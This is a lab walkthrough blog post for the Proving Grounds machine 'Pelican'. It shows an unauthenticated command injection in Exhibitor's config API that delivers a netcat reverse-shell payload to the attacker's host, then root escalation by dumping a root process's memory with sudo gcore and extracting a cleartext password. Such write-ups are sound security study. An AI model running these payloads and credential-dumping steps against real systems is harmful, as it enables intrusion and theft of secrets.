---
layout: post
title: "Offsec Proving Grounds - Pelican Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-22
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, rce, sudo]
img: ":2025-11-22-pelican/Pasted-image-20251122142620.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Pelican — Proving Grounds

**IP:** 192.168.170.98
**OS:** Linux (Debian 10)
**Stack:** Exhibitor for Zookeeper 1.0 / Zookeeper 3.4.6 / nginx 1.14.2
**Vulnerability chain:** Unauthenticated command injection in Exhibitor UI → shell as charles → sudo gcore dumps password-store process memory → cleartext root password → su root

---

## 1. Overview

Pelican runs an Exhibitor web UI for managing a Zookeeper instance — a combination that's been vulnerable since 2019 and is still found in the wild on older infrastructure deployments. The initial foothold is a no-auth command injection in the config API endpoint. The escalation is one of the more unusual paths I've seen: the box runs a `password-store` process as root that holds a plaintext credential in memory, and charles has sudo rights to `gcore` — a GNU debugging tool that dumps a process's memory to disk. Combining those two facts gives you the root password via `strings`.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.170.98
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.9p1 Debian |
| 139/445 | SMB | Samba 4.9.5-Debian |
| 631 | IPP | CUPS 2.2 |
| 2181 | Zookeeper | 3.4.6-1569965 (built 02/20/2014) |
| 2222 | SSH | OpenSSH 7.9p1 Debian |
| 8080 | HTTP | Jetty 1.0 (404 on root) |
| 8081 | HTTP | nginx 1.14.2 |
| 34051 | Java RMI | — |

The interesting combination is port 2181 (Zookeeper) alongside port 8081, which immediately redirects to `http://pelican:8080/exhibitor/v1/ui/index.html`. That URL pattern — `exhibitor/v1` — is a well-known attack surface.

### 2.2 Web Enumeration

Navigating to port 8081 redirected to the Exhibitor for Zookeeper management UI on port 8080. The UI loaded without any authentication prompt — no login, no credentials required.

![:img](:2025-11-22-pelican/Pasted-image-20251122142620.png)

I noted the `serversSpec` value in the Exhibitor config tab showed `1:pelican` and the `serverId` was `1`. These values need to match in the exploit payload.

![:img](:2025-11-22-pelican/Pasted-image-20251122142655.png)

---

## 3. Vulnerability Identification

Searching for Exhibitor vulnerabilities returned EDB-48654 — an unauthenticated command injection in the `/exhibitor/v1/config/set` API endpoint. The `javaEnvironment` field in the JSON body is passed to a shell command during config application without sanitisation. Since there's no authentication on the Exhibitor UI, this is an unauthenticated RCE.

The exploit script wraps the curl POST and handles the payload construction automatically.

---

## 4. Exploitation

### Step 1 — Trigger Exhibitor RCE

I started a listener and ran the exploit script:

```bash
nc -nlvp 4444
```

```bash
./exhibitor.sh 192.168.170.98 8080 192.168.45.245 4444
```

The script POSTs a JSON config update to `/exhibitor/v1/config/set` with the `javaEnvironment` field set to:

```
$(/bin/nc -e /bin/sh 192.168.45.245 4444 &)
```

When Exhibitor applies the config change it evaluates the shell substitution and the netcat reverse shell fires.

**Why it works:** Exhibitor executes `javaEnvironment` values as part of its JVM startup configuration by passing them through a shell. With no authentication on the endpoint, any unauthenticated caller can POST arbitrary shell commands that execute in the context of the Exhibitor process.

The shell connected back immediately:

```
connect to [192.168.45.245] from (UNKNOWN) [192.168.170.98] 53850
```

I stabilised with a Python PTY:

```bash
python -c 'import pty; pty.spawn("/bin/bash");'
```

Shell is `charles` in `/opt/zookeeper`.

![:img](:2025-11-22-pelican/Pasted-image-20251122142737.png)

---

## 5. Post-Exploitation

I grabbed local.txt from charles's home directory:

```bash
cat /home/charles/local.txt
```

**local.txt:** `fea58ab9393083fd8b05847d15ad085a`

Then ran `sudo -l` to check for privilege escalation vectors:

```
User charles may run the following commands on pelican:
    (ALL) NOPASSWD: /usr/bin/gcore
```

`gcore` is the GNU core dump utility — it dumps a live process's memory to a file. Running it as root means I can dump memory from any process, including root-owned ones.

---

## 6. Privilege Escalation

### Step 1 — Identify a privileged process with credentials in memory

```bash
ps auxwww | grep -i pass
```

```
root   492  0.0  0.0   2276  76 ?  Ss  /usr/bin/password-store
```

A process called `password-store` running as root with PID 492. The name alone suggests it's holding credentials.

![:img](:2025-11-22-pelican/Pasted-image-20251122150757.png)

### Step 2 — Dump the process memory with gcore

```bash
sudo /usr/bin/gcore 492
```

```
Saved corefile core.492
[Inferior 1 (process 492) detached]
```

**Why it works:** `gcore` attaches to a running process and writes its full memory space to a core file. Because the `password-store` binary stores credentials in memory as plaintext strings, `strings` can extract them directly from the dump.

### Step 3 — Extract the root password from the core dump

```bash
strings core.492 | grep -A1 "Password"
```

```
001 Password: root:
ClogKingpinInning731
```

![:img](:2025-11-22-pelican/Pasted-image-20251122150826.png)
![:img](:2025-11-22-pelican/Pasted-image-20251122150853.png)

### Step 4 — Escalate to root

```bash
su root
# Password: ClogKingpinInning731
```

```
root@pelican:/opt/zookeeper#
```

---

## 7. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
pelican
root
28e820c26b5d86cc874ff8c6789a1f17
```

![:img](:2025-11-22-pelican/Pasted-image-20251122151222.png)

---

## 8. What I Learned

**What worked:**
- The Exhibitor UI landing without any auth prompt was the immediate tell — no credentials required means the config API is also unprotected, and the `javaEnvironment` field is a classic command injection sink
- `sudo -l` should always be the first thing you run after getting a foothold — `gcore` looks like an obscure tool but the ability to dump any process's memory as root is extremely powerful

**What I got stuck on:**
- The initial notes had the RFI documented but flags weren't captured — the exploit ran clean, the gap was just not following through to the proof step after getting root

**Key takeaway:**
`gcore` as a sudo privilege is a non-obvious but devastating escalation path. Any process running as root that might hold credentials in memory — password managers, secret stores, database clients — becomes a target. `ps auxwww` plus `strings` on the dump is all it takes. It's worth adding `gcore` to the sudo privesc checklist alongside the more common entries like `vim`, `find`, and `python`.

---

## 9. References

- EDB-48654: [https://www.exploit-db.com/exploits/48654](https://www.exploit-db.com/exploits/48654) — Exhibitor for Zookeeper unauthenticated RCE
- Exploit script (bash port): [https://github.com/thehunt1s0n/Exihibitor-RCE](https://github.com/thehunt1s0n/Exihibitor-RCE)
- `gcore` privesc: dump root process memory → `strings` → credential extraction
